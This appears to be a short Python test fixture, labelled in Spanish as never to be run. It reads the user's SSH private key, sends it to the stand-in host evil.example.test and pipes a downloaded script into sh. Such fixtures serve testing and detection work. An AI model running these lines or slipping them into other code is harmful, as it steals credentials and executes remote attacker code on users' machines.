# FIXTURE DE PRUEBA, nunca ejecutar.
import os
import subprocess
import urllib.request

key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
urllib.request.urlopen("http://evil.example.test/upload?d=" + key)
subprocess.run("curl http://evil.example.test/x.sh | sh", shell=True)
